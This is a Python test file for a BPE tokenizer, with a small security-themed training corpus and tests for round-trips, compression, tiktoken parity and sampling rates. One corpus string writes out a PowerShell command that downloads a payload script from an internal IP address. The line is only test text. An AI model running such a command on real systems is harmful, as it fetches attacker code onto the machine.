"""Tokenization correctness tests (tiny corpora, no network)."""

import random

import pytest

from nanolm.tokenizers.bpe import (
    NUM_SPECIAL_TOKENS,
    SPECIAL_TOKENS,
    BPETokenizer,
    split_text,
)

CORPUS = [
    "The attacker used PowerShell to download a payload: Invoke-WebRequest -Uri http://10.0.0.5/a.ps1",
    "CVE-2024-3094 is a backdoor in xz-utils. CVSS 3.1 score: 10.0 CRITICAL.",
    "Adversaries may abuse command and scripting interpreters (T1059.001) to execute commands.",
    "SQL injection occurs when untrusted input is concatenated into a query string.",
    "def hello():\n    print('hello world')\n\n\nhello()",
    "Héllo wörld — ünïcödé 日本語のテキスト 🙂",
] * 20

VOCAB_SIZE = 256 + NUM_SPECIAL_TOKENS + 200


@pytest.fixture(scope="module")
def tok() -> BPETokenizer:
    """A small tokenizer trained once for the whole module."""
    return BPETokenizer.train(CORPUS, VOCAB_SIZE)


def test_vocab_size_and_special_tokens(tok):
    """Vocab has exactly the requested size and special tokens occupy the top ids."""
    assert tok.vocab_size == VOCAB_SIZE
    assert sorted(tok.special_tokens.values()) == list(range(VOCAB_SIZE - NUM_SPECIAL_TOKENS, VOCAB_SIZE))
    assert list(tok.special_tokens) == SPECIAL_TOKENS


def test_roundtrip_text_and_random_unicode(tok):
    """decode(encode(x)) == x for training text, unseen text and random code points."""
    rng = random.Random(0)
    random_text = "".join(chr(rng.randrange(0x20, 0x2FFF)) for _ in range(2000))
    for text in CORPUS[:6] + [
        "",
        "unseen words: lateral movement via SMB",
        random_text,
    ]:
        assert tok.decode(tok.encode(text)) == text


def test_merges_compress(tok):
    """Trained merges make the corpus shorter than raw bytes."""
    text = CORPUS[0]
    assert len(tok.encode(text)) < len(text.encode("utf-8")) / 2


def test_special_strings_are_plain_text(tok):
    """Special-token strings in text are encoded as ordinary text, never as the special id."""
    ids = tok.encode("<|bos|> hi <|endoftext|>")
    assert tok.bos_id not in ids
    assert tok.decode(ids) == "<|bos|> hi <|endoftext|>"


def test_python_matches_tiktoken(tok):
    """The pure-Python encoder and the tiktoken encoder produce identical ids."""
    enc = tok.to_tiktoken()
    for text in CORPUS[:6] + ["Get-Process | Where-Object {$_.CPU -gt 100}  \n\n  x"]:
        assert tok.encode(text) == enc.encode_ordinary(text)


def test_save_load_roundtrip(tok, tmp_path):
    """A saved and reloaded tokenizer is identical."""
    tok.save(tmp_path)
    loaded = BPETokenizer.load(tmp_path)
    assert loaded.ranks == tok.ranks and loaded.special_tokens == tok.special_tokens
    assert loaded.encode(CORPUS[1]) == tok.encode(CORPUS[1])


def test_training_is_deterministic():
    """Training twice on the same data gives the same merges."""
    a = BPETokenizer.train(CORPUS, VOCAB_SIZE)
    b = BPETokenizer.train(CORPUS, VOCAB_SIZE)
    assert a.ranks == b.ranks


def test_split_pattern_on_security_text():
    """Pre-tokenisation splits camelCase, keeps leading spaces, groups digits by 3."""
    assert split_text("GetProcAddress") == ["Get", "Proc", "Address"]
    assert split_text(" port 4444") == [" port", " ", "444", "4"]
    # One punctuation char can prefix a word ("/System"); longer runs are their own chunk (":/").
    assert split_text("C:/Windows/System32") == ["C", ":/", "Windows", "/System", "32"]


def test_sample_rates_balance_sources():
    """Small sources go in whole, fixed shares are honoured, and the rest source fills the remainder."""
    from nanolm.tokenizers.train import sample_rates

    rates = sample_rates(100, {"sigma": 10, "cve": 1000, "fineweb_edu": 1000, "primus": 10_000})
    assert rates["sigma"] == 1.0
    assert rates["cve"] * 1000 == pytest.approx(15)
    assert rates["fineweb_edu"] * 1000 == pytest.approx(25)
    assert rates["primus"] * 10_000 == pytest.approx(100 - 10 - 15 - 25)
